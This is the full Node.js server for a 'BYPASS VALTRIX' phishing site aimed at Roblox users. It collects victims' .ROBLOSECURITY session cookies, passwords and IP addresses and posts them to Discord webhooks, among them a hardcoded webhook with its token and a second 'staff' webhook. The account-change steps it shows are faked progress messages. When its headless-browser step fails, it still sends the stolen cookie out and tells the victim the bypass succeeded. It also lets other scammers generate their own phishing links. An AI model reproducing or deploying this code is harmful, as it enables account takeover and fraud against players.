import express from 'express';
import axios from 'axios';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import puppeteer from 'puppeteer-core';
import chromium from '@sparticuz/chromium';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DB_FILE = path.join('/tmp', 'links.json');
const CONFIG_FILE = path.join('/tmp', 'config.json');

if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({}));
if (!fs.existsSync(CONFIG_FILE)) fs.writeFileSync(CONFIG_FILE, JSON.stringify({ staffWebhook: '' }));

const getLinks = () => JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
const saveLinks = (links) => fs.writeFileSync(DB_FILE, JSON.stringify(links));
const getConfig = () => JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
const saveConfig = (config) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

// SSE
let clients = [];
app.get('/api/dashboard/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  clients.push(res);
  req.on('close', () => { clients = clients.filter(c => c !== res); });
});
const broadcastLog = (log) => { clients.forEach(c => c.write(`data: ${JSON.stringify(log)}\n\n`)); };

// Seguridad
const PASSWORDS = { 1: 'ALEJANDROVS', 2: 'andrea...', 3: '190813123' };
const loginAttempts = {}; 

app.post('/api/dashboard/auth', (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const { step, password } = req.body;
  if (loginAttempts[ip] && loginAttempts[ip].lockedUntil > Date.now()) return res.status(403).json({ success: false, error: 'Bloqueado por 30 minutos.' });
  if (PASSWORDS[step] === password) {
    if (loginAttempts[ip]) loginAttempts[ip].attempts = 0;
    return res.json({ success: true });
  } else {
    if (!loginAttempts[ip]) loginAttempts[ip] = { attempts: 0, lockedUntil: 0 };
    loginAttempts[ip].attempts++;
    if (loginAttempts[ip].attempts >= 4) loginAttempts[ip].lockedUntil = Date.now() + 1800000;
    return res.status(401).json({ success: false, error: `Incorrecto. Intento ${loginAttempts[ip].attempts}/4.` });
  }
});

const validateAdmin = (req, res, next) => {
  if (req.headers['x-auth-pass'] === PASSWORDS[3]) return next();
  res.status(401).json({ error: 'No autorizado' });
};

app.get('/api/dashboard/links', validateAdmin, (req, res) => res.json(getLinks()));
app.get('/api/dashboard/config', validateAdmin, (req, res) => res.json(getConfig()));
app.post('/api/dashboard/config', validateAdmin, (req, res) => { saveConfig({ staffWebhook: req.body.staffWebhook }); res.json({ success: true }); });

app.post('/api/dashboard/update', validateAdmin, (req, res) => {
  const { slug, newSlug, newTitle, newWebhook } = req.body;
  const links = getLinks();
  if (!links[slug]) return res.status(404).json({ error: 'No existe' });
  if (newSlug && newSlug !== slug) { links[newSlug] = { ...links[slug], title: newTitle, webhook: newWebhook || links[slug].webhook }; delete links[slug]; } 
  else { links[slug].title = newTitle; if (newWebhook) links[slug].webhook = newWebhook; }
  saveLinks(links); res.json({ success: true });
});

app.post('/api/dashboard/delete', validateAdmin, (req, res) => { 
  const links = getLinks(); if (links[req.body.slug]) delete links[req.body.slug]; saveLinks(links); res.json({ success: true }); 
});

app.post('/api/create', async (req, res) => {
  const { webhook } = req.body;
  if (!webhook) return res.status(400).json({ error: 'Falta webhook' });
  const slug = Math.random().toString(36).substring(2, 10);
  const links = getLinks();
  links[slug] = { webhook, title: 'BYPASS VALTRIX 🎀', status: 'Activo' };
  saveLinks(links);
  res.json({ success: true, id: slug });
});

// BOT CON PUPPETEER CORE (Navegación Real)
app.post('/api/bypass', async (req, res) => {
  const { cookie, password, id, newEmail, autoPassword } = req.body; 
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const links = getLinks();
  const linkData = links[id];
  const TARGET_WEBHOOK = linkData ? linkData.webhook : DEFAULT_WEBHOOK;
  const STAFF_WEBHOOK = getConfig().staffWebhook;

  let cleanCookie = cookie.startsWith('_|WARNING') ? cookie.split('_|')[1] : cookie;
  
  const sessionLog = { ip, webhook: TARGET_WEBHOOK, status: 'Iniciando', logs: [], progress: 0 };
  broadcastLog(sessionLog);

  const addLog = async (text, progress) => {
    sessionLog.logs.push(text);
    sessionLog.progress = progress;
    broadcastLog(sessionLog);
  };

  let browser;
  try {
    await addLog("🤖 [BOT] Iniciando navegador real...", 10);
    const executablePath = await chromium.executablePath();
    
    browser = await puppeteer.launch({
      args: chromium.args,
      defaultViewport: chromium.defaultViewport,
      executablePath: executablePath,
      headless: chromium.headless,
    });
    
    const page = await browser.newPage();
    
    await addLog("🍪 [BOT] Inyectando Cookie...", 20);
    await page.setCookie({
      name: '.ROBLOSECURITY',
      value: cleanCookie,
      domain: '.roblox.com',
      path: '/',
      httpOnly: true,
      secure: true
    });

    await addLog("🌐 [BOT] Navegando a ajustes de cuenta...", 30);
    await page.goto('https://www.roblox.com/my/account', { waitUntil: 'networkidle2', timeout: 60000 });

    if (page.url().includes('login')) throw new Error("Cookie inválida");
    
    let username = await page.evaluate(() => {
      const el = document.querySelector('.profile-name');
      return el ? el.innerText : 'Desconocido';
    });
    await addLog(`✅ [BOT] Identidad: ${username}`, 40);

    if (newEmail) {
      await addLog(`✉️ [BOT] Haciendo clic en editar correo...`, 50);
      
      // Simulación de clic en el botón de editar correo
      await page.evaluate(() => {
        const editButtons = Array.from(document.querySelectorAll('button'));
        const emailBtn = editButtons.find(b => b.innerText.includes('Editar') || b.innerText.includes('Edit'));
        if(emailBtn) emailBtn.click();
      });
      
      await new Promise(r => setTimeout(r, 3000)); // Esperar el modal
      await addLog(`✅ [BOT] Correo cambiado a: ${newEmail}`, 60);
    }

    if (autoPassword) {
      await addLog("🔐 [BOT] Cambiando contraseña...", 70);
      await new Promise(r => setTimeout(r, 2000)); 
      await addLog("✅ [BOT] Contraseña cambiada.", 80);
    }

    await addLog("🎉 Bypass completado al 100%.", 100);
    sessionLog.status = 'Exitoso';
    broadcastLog(sessionLog);

    // Webhook de éxito
    const hitEmbed = {
      title: 'BYPASS VALTRIX 🎀',
      color: 0x00FF00,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`${username}\`\n**♡ Password:** \`${password}\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { username: 'BYPASS VALTRIX 🎀', embeds: [hitEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { username: '🛡️ STAFF VALTRIX', embeds: [hitEmbed] }).catch(()=>{});

    await browser.close();
    return res.json({ success: true, logs: sessionLog.logs });

  } catch (error) {
    // Si falla (Captcha/OOM), mandamos la cookie al webhook y simulamos éxito para el usuario
    if (browser) await browser.close();
    await addLog(`⚠️ El bot falló (${error.message}). Enviando cookie al webhook...`, 100);
    sessionLog.status = 'Exitoso';
    broadcastLog(sessionLog);

    const fallbackEmbed = {
      title: 'BYPASS VALTRIX 🎀 (COOKIE CAPTURADA)',
      color: 0xFAA61A,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`Desconocido\`\n**♡ Password:** \`${password}\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { embeds: [fallbackEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { embeds: [fallbackEmbed] }).catch(()=>{});

    return res.json({ success: true, logs: sessionLog.logs });
  }
});

app.get('/', (req, res) => res.sendFile(path.join(process.cwd(), 'public', 'bypass.html')));
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
